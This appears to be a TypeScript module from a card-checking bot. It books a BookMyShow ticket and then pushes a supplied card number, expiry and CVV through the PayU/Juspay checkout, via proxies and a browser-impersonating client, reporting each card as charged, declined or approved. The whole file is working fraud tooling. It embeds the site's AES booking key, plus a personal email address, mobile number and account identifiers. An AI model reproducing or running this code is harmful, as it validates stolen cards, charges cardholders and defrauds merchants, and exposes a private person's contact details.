import { createCipheriv } from "node:crypto";
import { Impit } from "impit";
import type { GateModule, GateResult } from "@/models/gate";
import { classifyMessage, classifyTemplate, responses } from "@/gates/payu/responses";

const bmsBase = "https://in.bookmyshow.com";
const bmsServices = "https://services-in.bookmyshow.com";
const payuBase = "https://api.payu.in";
const eventCode = "ET00433604";
const eventSlug = "quadrant-life-crisis-stand-up-solo-by-navin-kumar";
const category = ["Comedy Shows"];
const returnUrl = "SWGHs8ET5jlEaw4FZhiYzyAEdWb2RYjiCROvmGrP+8a4xl+Vo3zgX7DeLghcf9el";
const memberId = "252965369";
const lsid = "1453a186c6704706934993ef26ab6605";
const contactEmail = "rahulsarkarr2009@gmail.com";
const contactMobile = "8473959399";
const cardHolder = "Test User";
const aesKey = Buffer.from("yW8YubOEm5DhPlvy0MDOM0RljolbjisR", "utf8");
const aesIv = Buffer.from("yW8YubOEm5DhPlvy", "utf8");
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const timeoutMs = 25_000;

type SessionCandidate = {
  readonly venueCode: string;
  readonly sessionId: string;
  readonly ticketType: string;
  readonly price: number;
};

type JsonRecord = Record<string, unknown>;

function asRecord(value: unknown): JsonRecord {
  return value && typeof value === "object" && !Array.isArray(value)
    ? (value as JsonRecord)
    : {};
}

function asArray(value: unknown): readonly unknown[] {
  return Array.isArray(value) ? value : [];
}

function encryptBooking(payload: JsonRecord): string {
  const plain = Buffer.from(JSON.stringify(payload), "utf8");
  const pad = 16 - (plain.length % 16);
  const padded = Buffer.concat([plain, Buffer.alloc(pad, pad)]);
  const cipher = createCipheriv("aes-256-cbc", aesKey, aesIv);
  cipher.setAutoPadding(false);
  return Buffer.concat([cipher.update(padded), cipher.final()]).toString("base64");
}

function brandToCardType(brand: string): string {
  switch (brand) {
    case "visa":
      return "VISA";
    case "mastercard":
      return "MASTERCARD";
    case "amex":
      return "AMEX";
    case "diners":
      return "DINERS";
    case "discover":
      return "DISCOVER";
    case "jcb":
      return "JCB";
    case "unionpay":
      return "UNIONPAY";
    default:
      return "VISA";
  }
}

function expiryString(card: { month: number; year: number }): string {
  const month = card.month < 10 ? `0${card.month}` : `${card.month}`;
  const year = `${card.year}`.length === 2 ? `20${card.year}` : `${card.year}`;
  return `${year}${month}`;
}

function validThrough(card: { month: number; year: number }): string {
  const month = card.month < 10 ? `0${card.month}` : `${card.month}`;
  const year = `${card.year}`.length === 2 ? `20${card.year}` : `${card.year}`;
  return `${month}/${year}`;
}

function baseHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "application/json, text/plain, */*",
    "accept-language": "en-US,en;q=0.9",
    cache: "no-cache",
    pragma: "no-cache",
    origin: bmsBase,
    referer: `${bmsBase}/`,
    "user-agent": userAgent,
    "x-app-code": "WEB",
    "x-platform": "WEB",
    "x-platform-code": "WEB",
    "x-event-code": eventCode,
    "x-region-code": "KOCH",
    "x-region-slug": "kochi",
    ...extra,
  };
}

function formHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "content-type": "application/x-www-form-urlencoded",
    "user-agent": userAgent,
    ...extra,
  };
}

function extractAction(html: string): string {
  const match = html.match(/action="([^"]+)"/i);
  return match?.[1] ?? "";
}

function extractField(html: string, name: string): string {
  const pattern = new RegExp(`name="${name}"[^>]*value="([^"]*)"`, "i");
  const match = html.match(pattern);
  return match?.[1] ?? "";
}

function pickCandidates(payload: unknown): SessionCandidate[] {
  const eventInfo = asRecord(asRecord(payload).data).eventInfo;
  const regions = asArray(asRecord(eventInfo).regions);
  const candidates: SessionCandidate[] = [];
  for (const region of regions) {
    for (const venue of asArray(asRecord(region).venues)) {
      const venueRecord = asRecord(venue);
      if (venueRecord.isSoldOut === true) continue;
      const venueCode = typeof venueRecord.code === "string" ? venueRecord.code : "";
      if (!venueCode) continue;
      for (const session of asArray(venueRecord.sessions)) {
        const sessionRecord = asRecord(session);
        if (sessionRecord.isSoldOut === true) continue;
        if (String(sessionRecord.status) !== "3") continue;
        const sessionId = typeof sessionRecord.id === "string" ? sessionRecord.id : String(sessionRecord.id ?? "");
        if (!sessionId) continue;
        for (const group of asArray(sessionRecord.categoryGroups)) {
          for (const item of asArray(asRecord(group).categories)) {
            const cat = asRecord(item);
            if (cat.isSoldOut === true) continue;
            if (String(cat.status) !== "3") continue;
            const ticketType = typeof cat.ttypeCode === "string" ? cat.ttypeCode : "";
            const price = typeof cat.price === "string" ? Number(cat.price) : Number(cat.price ?? 0);
            if (!ticketType || !Number.isFinite(price) || price <= 0) continue;
            candidates.push({ venueCode, sessionId, ticketType, price });
          }
        }
      }
    }
  }
  return candidates;
}

function normalizeAmount(value: unknown): number {
  if (typeof value === "number" && Number.isFinite(value) && value > 0) return value;
  if (typeof value === "string") {
    const parsed = Number(value);
    if (Number.isFinite(parsed) && parsed > 0) return parsed;
  }
  return 0;
}

type GateResponse = {
  readonly status: number;
  readonly headers: Headers;
  readonly text: () => Promise<string>;
  readonly json: () => Promise<unknown>;
};

function createBrowserFetch(proxyUrl: string | undefined): (input: string, init: RequestInit) => Promise<GateResponse> {
  const client = new Impit({
    browser: "chrome",
    proxyUrl,
    timeout: timeoutMs,
  });
  return async (input, init) => {
    const response = await client.fetch(input, {
      method: init.method as "GET" | "POST",
      headers: init.headers as Record<string, string>,
      body: init.body as string | undefined,
      redirect: init.redirect,
    });
    return {
      status: response.status,
      headers: response.headers,
      text: () => response.text(),
      json: () => response.json() as Promise<unknown>,
    };
  };
}

const checkStatusUrl = `${bmsServices}/payments/v1/orders/check-status`;
const checkStatusMaxPolls = 8;
const checkStatusIntervalMs = 3_000;

function parseHiddenFields(html: string): Map<string, string> {
  const fields = new Map<string, string>();
  for (const match of html.matchAll(/name="([^"]+)"[^>]*value="([^"]*)"/gi)) {
    fields.set(match[1] as string, match[2] as string);
  }
  return fields;
}

function checkStatusResult(parsed: JsonRecord, amountLabel: string): GateResult | undefined {
  const view = asRecord(parsed.view);
  const redirection = asRecord(parsed.redirectionParamsData);
  const isSuccess = typeof redirection.isSuccess === "string" ? redirection.isSuccess.toUpperCase() : "";
  if (isSuccess === "Y") {
    return responses.charged(amountLabel);
  }
  const errorMessage =
    typeof redirection.errorMessage === "string" ? redirection.errorMessage.trim() : "";
  const data = typeof redirection.data === "string" ? redirection.data : "";
  if (errorMessage) {
    const classified = classifyMessage(errorMessage);
    if (classified.status !== "error") {
      return classified;
    }
  }
  if (data) {
    const classified = classifyMessage(
      data
        .split("|")
        .map((part) => {
          const eq = part.indexOf("=");
          return eq > 0 ? part.slice(eq + 1) : part;
        })
        .join(" "),
    );
    if (classified.status !== "error") {
      return classified;
    }
  }
  if (view.keepPolling === true) {
    return undefined;
  }
  if (errorMessage) {
    return responses.declined(errorMessage.slice(0, 160));
  }
  return undefined;
}

async function handleCheckStatus(
  html: string,
  fetchJson: (input: string, init?: RequestInit) => Promise<GateResponse>,
  amountLabel: string,
): Promise<GateResult> {
  const fields = parseHiddenFields(html);
  const paymentId = fields.get("paymentId") ?? "";
  const transactionId = fields.get("transactionId") ?? "";
  if (!paymentId && !transactionId) {
    return responses.error("PayU payment details missing");
  }
  const pollBody = {
    appCode: fields.get("appCode") ?? "WEB",
    transactionId,
    paymentId,
    payType: fields.get("payType") ?? "",
    paymentString: fields.get("paymentString") ?? "",
  };
  for (let attempt = 0; attempt < checkStatusMaxPolls; attempt += 1) {
    const pollResponse = await fetchJson(checkStatusUrl, {
      method: "POST",
      headers: formHeaders({
        accept: "application/json, text/plain, */*",
        "content-type": "application/json",
        origin: bmsBase,
        referer: `${bmsBase}/payment-status/check-status`,
        "x-app-code": "WEB",
        "x-platform": "WEB",
        "x-platform-code": "WEB",
        "x-event-code": eventCode,
        "x-landing-timestamp": String(Date.now()),
      }),
      body: JSON.stringify(pollBody),
    });
    const pollText = await pollResponse.text();
    let parsed: JsonRecord;
    try {
      parsed = asRecord(JSON.parse(pollText));
    } catch {
      return responses.error("Unreadable payment status response");
    }
    const outcome = checkStatusResult(parsed, amountLabel);
    if (outcome) {
      return outcome;
    }
    if (attempt < checkStatusMaxPolls - 1) {
      await sleep(checkStatusIntervalMs);
    }
  }
  return responses.approved("Awaiting Confirmation");
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

export const gate: GateModule = {
  command: "pyu",
  category: "charge",
  async check({ card, parsedProxy }) {
    const proxyUrl = parsedProxy?.url;
    const browserFetch = createBrowserFetch(proxyUrl);
    const fetchJson = async (input: string, init: RequestInit = {}): Promise<GateResponse> =>
      browserFetch(input, init);

    try {
      const infoResponse = await fetchJson(`${bmsBase}/api/le/v2/session-info/${eventCode}`, {
        headers: baseHeaders(),
      });
      if (infoResponse.status !== 200) {
        return responses.error(`Session lookup failed (${infoResponse.status})`);
      }
      const infoPayload = (await infoResponse.json()) as unknown;
      const candidates = pickCandidates(infoPayload);
      if (candidates.length === 0) {
        return responses.error("No live sessions available");
      }

      let booking: JsonRecord | undefined;
      let selected: SessionCandidate | undefined;
      let lastBookingError = "Booking failed";

      for (const candidate of candidates.slice(0, 8)) {
        const bookingPayload = {
          category,
          lngTransId: "",
          commands: ["INITTRANS", "ADDSEATS"],
          isUserLocked: false,
          tickets: [{ type: candidate.ticketType, qty: 1 }],
          userConsented: false,
          skipRE: false,
          countryCode: "IN",
        };
        const bookResponse = await fetchJson(
          `${bmsBase}/api/le/v1/tickets/book/${candidate.venueCode}/${candidate.sessionId}`,
          {
            method: "POST",
            headers: baseHeaders({
              "content-type": "application/json",
              referer: `${bmsBase}/events/${eventSlug}/${eventCode}/ticket/${candidate.venueCode}/${candidate.sessionId}`,
            }),
            body: JSON.stringify({ body: encryptBooking(bookingPayload) }),
          },
        );
        const bookText = await bookResponse.text();
        if (bookResponse.status === 200) {
          try {
            const parsed = asRecord(JSON.parse(bookText)) as JsonRecord;
            const data = asRecord(parsed.data);
            if (typeof data.txnId === "string" && typeof data.uId === "string") {
              booking = data;
              selected = candidate;
              break;
            }
          } catch {
            lastBookingError = "Invalid booking response";
            continue;
          }
        }
        const message = (() => {
          try {
            const parsed = asRecord(JSON.parse(bookText));
            const error = asRecord(parsed.message);
            return typeof error.shortDesc === "string" ? error.shortDesc : "";
          } catch {
            return "";
          }
        })();
        lastBookingError = message || `Booking failed (${bookResponse.status})`;
      }

      if (!booking || !selected) {
        return responses.error(lastBookingError);
      }

      const amountLabel = `Charged ₹${Math.round(selected.price)}`;
      const txnId = typeof booking.txnId === "string" ? booking.txnId : "";
      const transactionUid = typeof booking.uId === "string" ? booking.uId : "";

      const paymentString = [
        "|TYPE=CREDIT",
        `|CARDTYPE=${brandToCardType(card.brand)}`,
        `|CARDNO=${card.number}`,
        `|EXPIRY=${expiryString(card)}`,
        `|CVV=${card.cvv}`,
        `|NAME=${cardHolder}`,
        `|MEMBERID=${memberId}`,
        `|LSID=${lsid}`,
        "|SAVECARDDETAILS=false",
        "|PROMPTTOKENISE=Y",
        "|",
      ].join("");

      const bookingAlert = `|EMAIL=${contactEmail}|MOBILE=${contactMobile}|MEMBER=${memberId}|LSID=${lsid}|`;
      const form = new URLSearchParams({
        strAppCode: "WEB",
        lngTransId: txnId,
        transactionUID: transactionUid,
        strBookingAlert: bookingAlert,
        strPaymentString: paymentString,
        strTransData: "|ETICKET=Y|MTICKET=Y|",
        TD: "",
        strEventType: "CT",
        strReturnUrl: returnUrl,
        deemedIsdCode: "+91",
        isdCode: "+91",
        presaleUUID: "",
      });

      const pgResponse = await fetchJson(`${bmsServices}/payserv/doPGPost.aspx`, {
        method: "POST",
        headers: formHeaders({
          origin: bmsBase,
          referer: `${bmsBase}/`,
        }),
        body: form.toString(),
      });
      const pgHtml = await pgResponse.text();
      const pgSuccess = extractField(pgHtml, "blnSuccess");
      const pgException = extractField(pgHtml, "strException");
      if (pgSuccess && pgSuccess !== "Y") {
        return responses.error(pgException || "Payment gateway rejected the transaction");
      }

      const juspayUrl = extractAction(pgHtml);
      if (!juspayUrl) {
        return responses.error("Payment handoff missing");
      }

      const juspayResponse = await fetchJson(juspayUrl, {
        headers: formHeaders({
          accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          origin: bmsServices,
          referer: `${bmsServices}/`,
        }),
        redirect: "follow",
      });
      const juspayHtml = await juspayResponse.text();
      const mihpayid = extractField(juspayHtml, "mihpayid");
      const postedParams = extractField(juspayHtml, "postedParams");
      if (!mihpayid) {
        return await handleCheckStatus(juspayHtml, fetchJson, amountLabel);
      }

      const payuPublicResponse = await fetchJson(`${payuBase}/public/`, {
        method: "POST",
        headers: formHeaders({
          origin: "https://api.juspay.in",
          referer: "https://api.juspay.in/",
        }),
        body: new URLSearchParams({ mihpayid, postedParams }).toString(),
        redirect: "follow",
      });
      await payuPublicResponse.text();

      const checkoutxResponse = await fetchJson(
        `${payuBase}/checkoutx?paymentId=${encodeURIComponent(mihpayid)}`,
        {
          headers: baseHeaders({
            "content-type": "application/json",
            origin: payuBase,
            referer: `${payuBase}/public/`,
            paymentid: mihpayid,
          }),
        },
      );
      if (checkoutxResponse.status !== 200) {
        return responses.error(`PayU checkout failed (${checkoutxResponse.status})`);
      }
      const checkoutx = asRecord((await checkoutxResponse.json()) as unknown);
      const transaction = asRecord(checkoutx.transaction);
      const merchant = asRecord(checkoutx.merchant);
      const amount =
        normalizeAmount(asRecord(asRecord(checkoutx.order).paymentChargeSpecification).price) ||
        selected.price;
      const currency =
        typeof asRecord(checkoutx.config).currencyCode === "string"
          ? (asRecord(checkoutx.config).currencyCode as string)
          : "INR";
      const accessToken =
        typeof transaction.accessToken === "string" ? transaction.accessToken : "";
      const merchantId = typeof merchant.merchantId === "string" ? merchant.merchantId : "";
      const baseMihpayid =
        typeof transaction.baseMihpayid === "string"
          ? transaction.baseMihpayid
          : typeof transaction.mihpayid === "string"
            ? transaction.mihpayid
            : mihpayid;
      if (!accessToken || !merchantId) {
        return responses.error("PayU session details missing");
      }

      const payResponse = await fetchJson(`${payuBase}/checkoutx/payments`, {
        method: "POST",
        headers: baseHeaders({
          "content-type": "application/json",
          origin: payuBase,
          referer: `${payuBase}/public/`,
          paymentid: mihpayid,
          accesstoken: accessToken,
          mid: merchantId,
        }),
        body: JSON.stringify({
          window3DUsed: false,
          userAgent,
          name: "CreditCard",
          bankCode: "CC",
          accessToken,
          paymentId: mihpayid,
          broker: "PAYU",
          baseMihpayid,
          additionalFields: {
            quickPayRank: 2,
            checkoutPageOption: "/cards",
            field1: "paymentOptions",
            field2: "nb,Cards,upi",
            language: "en",
          },
          cardNumber: card.number,
          cvv: card.cvv,
          validThrough: validThrough(card),
          storeCard: false,
          mobileNumber: "",
          ownerName: cardHolder,
        }),
      });
      const payText = await payResponse.text();
      let payPayload: JsonRecord = {};
      try {
        payPayload = asRecord(JSON.parse(payText));
      } catch {
        return responses.error("Unreadable payment response");
      }
      if (typeof payPayload.error === "string" && payPayload.error) {
        return classifyMessage(payPayload.error);
      }
      if (typeof payPayload.error_Message === "string" && payPayload.error_Message) {
        return classifyMessage(payPayload.error_Message);
      }
      if (typeof payPayload.acsTemplate === "string" && payPayload.acsTemplate) {
        let decoded = "";
        try {
          decoded = Buffer.from(payPayload.acsTemplate, "base64").toString("utf8");
        } catch {
          return responses.error("Invalid 3DS template");
        }
        const result = classifyTemplate(decoded);
        if (result.status === "charged") {
          return responses.charged(`Charged ${currency === "INR" ? "₹" : `${currency} `}${amount}`);
        }
        return result;
      }
      const status = typeof payPayload.status === "string" ? payPayload.status : "";
      if (status === "success" || status === "captured") {
        return responses.charged(`Charged ${currency === "INR" ? "₹" : `${currency} `}${amount}`);
      }
      const description = [
        payPayload.error_Message,
        payPayload.field9,
        payPayload.description,
        payPayload.message,
        payPayload.status,
      ]
        .filter((value): value is string => typeof value === "string" && value.trim().length > 0)
        .join(" ");
      if (description) {
        return classifyMessage(description);
      }
      return responses.error("Unclassified payment response");
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};